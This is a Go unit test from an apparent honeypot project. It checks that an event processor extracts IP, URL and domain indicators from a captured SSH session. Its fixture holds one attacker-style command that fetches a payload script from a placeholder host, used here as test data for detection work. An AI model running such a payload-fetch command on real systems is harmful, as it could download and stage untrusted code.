package event

import (
	"context"
	"encoding/json"
	"testing"
	"time"

	"github.com/rs/zerolog"

	"github.com/CarterPerez-dev/hive/internal/intel"
	"github.com/CarterPerez-dev/hive/pkg/types"
)

type processorStore struct {
	iocs []*types.IOC
}

func (*processorStore) InsertEvent(context.Context, *types.Event) error { return nil }
func (*processorStore) InsertCredential(context.Context, *types.Credential) error {
	return nil
}
func (*processorStore) InsertDetection(context.Context, *types.MITREDetection) error {
	return nil
}
func (*processorStore) UpsertAttacker(context.Context, *types.Attacker) error { return nil }
func (s *processorStore) UpsertIOC(_ context.Context, ioc *types.IOC) error {
	s.iocs = append(s.iocs, ioc)
	return nil
}
func (*processorStore) InsertRiskRecord(context.Context, *types.RiskRecord) error {
	return nil
}
func (*processorStore) RecordCorrelation(context.Context, *types.Event, time.Duration) (*types.CorrelationGroup, error) {
	return nil, nil
}

func TestPersistUsesIOCExtractorForStructuredEventData(t *testing.T) {
	store := &processorStore{}
	processor := &Processor{store: store, iocExtractor: nil, logger: zerolog.Nop()}
	// NewProcessor wires this extractor in production. Initialize it here to
	// exercise the same persistence path without requiring a running database.
	processor.iocExtractor = intel.NewExtractor()
	ev := &types.Event{
		ID: "event-1", SessionID: "session-1", SourceIP: "8.8.8.8",
		Timestamp: time.Now().UTC(), ServiceType: types.ServiceSSH,
		EventType:   types.EventCommand,
		ServiceData: json.RawMessage(`{"command":"curl https://example.org/payload.sh"}`),
	}
	if !processor.persist(context.Background(), ev, nil) {
		t.Fatal("expected event persistence to succeed")
	}
	seen := make(map[types.IOCType]bool)
	for _, ioc := range store.iocs {
		seen[ioc.Type] = true
	}
	for _, kind := range []types.IOCType{types.IOCIPv4, types.IOCURL, types.IOCDomain} {
		if !seen[kind] {
			t.Errorf("expected %s IOC to be extracted", kind)
		}
	}
}
